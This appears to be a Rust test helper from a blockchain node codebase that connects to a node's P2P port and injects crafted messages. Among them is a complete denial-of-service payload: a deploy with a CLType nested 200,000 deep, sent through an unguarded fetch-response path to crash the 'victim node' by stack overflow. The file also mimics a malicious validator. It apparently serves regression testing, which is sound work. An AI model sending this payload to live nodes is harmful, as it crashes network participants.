use std::{net::SocketAddr, pin::Pin, sync::Arc, time::Duration};

use bincode::Options;
use bytes::Bytes;
use futures::{SinkExt, StreamExt};
use openssl::ssl::{SslConnector, SslMethod, SslVerifyMode};
use tokio::net::TcpStream;
use tokio_openssl::SslStream;
use tokio_util::codec::{Framed, LengthDelimitedCodec};

use casper_types::{
    BlockHash, CLType, CLValue, Chainspec, Deploy, DeployHash, DeployHeader, Digest,
    ExecutableDeployItem, NamedArg, PublicKey, RuntimeArgs, TimeDiff, Timestamp, Transaction,
    TransactionId, U512,
};

use crate::{
    components::{
        fetcher::{FetchResponse, Tag},
        gossiper::Message as GossipMessage,
        network::Message as NetworkMessage,
    },
    protocol::Message as ProtocolMessage,
    tls,
    types::{transaction::ProposedTransaction, GossipedTransaction, LegacyDeploy},
};

/// Connects to a running node's P2P port and injects messages,
/// mimicking what a normal peer node would do.
pub(crate) struct MessageInjector {
    framed: Framed<SslStream<TcpStream>, LengthDelimitedCodec>,
}

impl MessageInjector {
    pub async fn connect(peer_addr: SocketAddr, chainspec: &Chainspec) -> Self {
        let (cert, key) = tls::generate_node_cert().expect("should generate TLS cert");

        let tcp_stream = TcpStream::connect(peer_addr)
            .await
            .expect("should connect TCP to peer");

        // Build a TLS connector matching the node's parameters (TLS 1.3, same cert shape).
        let mut builder =
            SslConnector::builder(SslMethod::tls_client()).expect("should build SSL connector");
        builder
            .set_min_proto_version(Some(openssl::ssl::SslVersion::TLS1_3))
            .expect("should set min TLS version");
        builder
            .set_certificate(cert.as_ref())
            .expect("should set certificate");
        builder
            .set_private_key(key.as_ref())
            .expect("should set private key");
        builder
            .check_private_key()
            .expect("cert and key should match");
        // Accept any peer certificate; we will not verify the server's cert.
        builder.set_verify_callback(SslVerifyMode::PEER, |_, _| true);

        let connector = builder.build();
        let mut ssl_config = connector.configure().expect("should configure SSL");
        ssl_config.set_verify_hostname(false);
        let ssl = ssl_config
            .into_ssl("casper-node")
            .expect("should create SSL");
        let mut tls_stream = SslStream::new(ssl, tcp_stream).expect("should wrap in SslStream");
        Pin::new(&mut tls_stream)
            .connect()
            .await
            .expect("TLS handshake should succeed");

        let maximum_net_message_size = chainspec.network_config.maximum_net_message_size;
        let mut framed = Framed::new(
            tls_stream,
            LengthDelimitedCodec::builder()
                .max_frame_length(maximum_net_message_size as usize)
                .new_codec(),
        );

        let handshake = NetworkMessage::<ProtocolMessage>::Handshake {
            network_name: chainspec.network_config.name.clone(),
            public_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            protocol_version: chainspec.protocol_config.version,
            consensus_certificate: None,
            is_syncing: false,
            chainspec_hash: Some(chainspec.hash()),
        };
        let handshake_bytes =
            rmp_serde::to_vec(&handshake).expect("should serialize handshake with MessagePack");
        framed
            .send(Bytes::from(handshake_bytes))
            .await
            .expect("should send handshake");

        tokio::time::timeout(Duration::from_secs(10), framed.next())
            .await
            .expect("should receive remote handshake within 10 seconds")
            .expect("remote handshake stream should not be closed")
            .expect("should read remote handshake frame");

        MessageInjector { framed }
    }

    fn bincode_opts() -> impl Options {
        bincode::options()
            .with_no_limit()
            .with_little_endian()
            .with_varint_encoding()
            .reject_trailing_bytes()
    }

    async fn send_payload(&mut self, msg: NetworkMessage<ProtocolMessage>) {
        let bytes = Self::bincode_opts()
            .serialize(&msg)
            .expect("should serialize payload message with bincode");
        self.framed
            .send(Bytes::from(bytes))
            .await
            .expect("should send payload message");
    }

    /// Sends a crafted `GetResponse { tag: LegacyDeploy, serialized_item }` that triggers
    /// a stack overflow in the victim node.
    ///
    /// Note: `Transaction::deserialize` for binary formats routes through `bytesrepr`
    /// (depth-limited), so the gossip path is protected.  The fetch-response path calls
    /// `bincode::deserialize` (bare free function = fixint encoding) on a `Deploy`
    /// deserialized via serde-derive, which has no depth guard on `CLType`.
    ///
    /// The inner `serialized_item` is built in a dedicated large-stack thread because
    /// the serde-derived `CLType::serialize` is equally recursive.
    pub async fn send_legacy_deploy_get_response_with_deep_cltype(&mut self) -> DeployHash {
        const DEPTH: usize = 200_000;

        let (serialized_item, deploy_hash) = std::thread::Builder::new()
            .stack_size(512 * 1024 * 1024) // 512 MB – enough for DEPTH serde frames in debug
            .spawn(move || {
                use casper_types::testing::TestRng;

                let rng = &mut TestRng::new();

                // Build Option(Option(…Bool)) iteratively on the heap; no stack growth here.
                let mut cl_type = CLType::Bool;
                for _ in 0..DEPTH {
                    cl_type = CLType::Option(Box::new(cl_type));
                }

                let cl_value = CLValue::from_components(cl_type, vec![]);
                let session_args =
                    RuntimeArgs::from(vec![NamedArg::new("x".to_string(), cl_value)]);
                let payment = ExecutableDeployItem::new_standard_payment(U512::from(10_000u64));
                let session =
                    ExecutableDeployItem::new_module_bytes(Default::default(), session_args);
                let header = DeployHeader::new(
                    PublicKey::random(rng),
                    Timestamp::zero(),
                    TimeDiff::from_millis(60_000),
                    1,
                    Digest::hash(b"body"),
                    vec![],
                    "casper-test".to_string(),
                );
                let deploy = Deploy::new(
                    DeployHash::new(Digest::hash(b"deploy")),
                    header,
                    payment,
                    session,
                );
                let deploy_hash = *deploy.hash();

                // The fetcher decodes serialized_item with `bincode::deserialize` (bare free
                // function = fixint encoding).  We must encode the payload the same way.
                let serialized = bincode::serialize(
                    &FetchResponse::<LegacyDeploy, DeployHash>::Fetched(LegacyDeploy::from(deploy)),
                )
                .expect("serialisation in large-stack thread must succeed");
                (serialized, deploy_hash)
            })
            .expect("thread spawned")
            .join()
            .expect("serialisation thread completed");

        self.send_payload(NetworkMessage::Payload(ProtocolMessage::GetResponse {
            tag: Tag::LegacyDeploy,
            serialized_item: Arc::from(serialized_item),
        }))
        .await;
        deploy_hash
    }

    /// Injects `transaction` into the connected node via the gossip protocol.
    ///
    /// Sends a `Gossip(id)` announcement followed by the full `Item` payload,
    /// matching the two-step gossip exchange a real peer would perform.
    pub async fn gossip_transaction(&mut self, transaction: Transaction, block_hash: BlockHash) {
        let gossiped_transaction = GossipedTransaction::new(transaction, block_hash);
        let item_id = gossiped_transaction.accepted_id();

        // Step 1: announce that we hold this transaction ID.
        self.send_payload(NetworkMessage::Payload(
            ProtocolMessage::GossipedTransactionGossiper(GossipMessage::Gossip(item_id)),
        ))
        .await;

        // Give the node time to decide it wants the item before we push it.
        tokio::time::sleep(Duration::from_millis(500)).await;

        // Step 2: send the full transaction body.
        self.send_payload(NetworkMessage::Payload(
            ProtocolMessage::GossipedTransactionGossiper(GossipMessage::Item(Box::new(
                gossiped_transaction,
            ))),
        ))
        .await;
    }

    /// Sends a `GetResponse { tag: ProposedTransaction, serialized_item }` carrying `transaction`.
    ///
    /// This mimics what a peer holding `transaction` (e.g. a malicious block-proposing
    /// validator) sends in response to the `block_validator`'s fetch of a transaction
    /// referenced by a proposed block: it is the wire path that bypasses the normal
    /// `GossipedTransactionGossiper` route used by [`Self::gossip_transaction`].
    pub async fn send_proposed_transaction_get_response(&mut self, transaction: Transaction) {
        let serialized_item = bincode::serialize(&FetchResponse::<
            ProposedTransaction,
            TransactionId,
        >::Fetched(ProposedTransaction::new(
            transaction,
        )))
        .expect("should serialize ProposedTransaction fetch response");

        self.send_payload(NetworkMessage::Payload(ProtocolMessage::GetResponse {
            tag: Tag::ProposedTransaction,
            serialized_item: Arc::from(serialized_item),
        }))
        .await;
    }
}
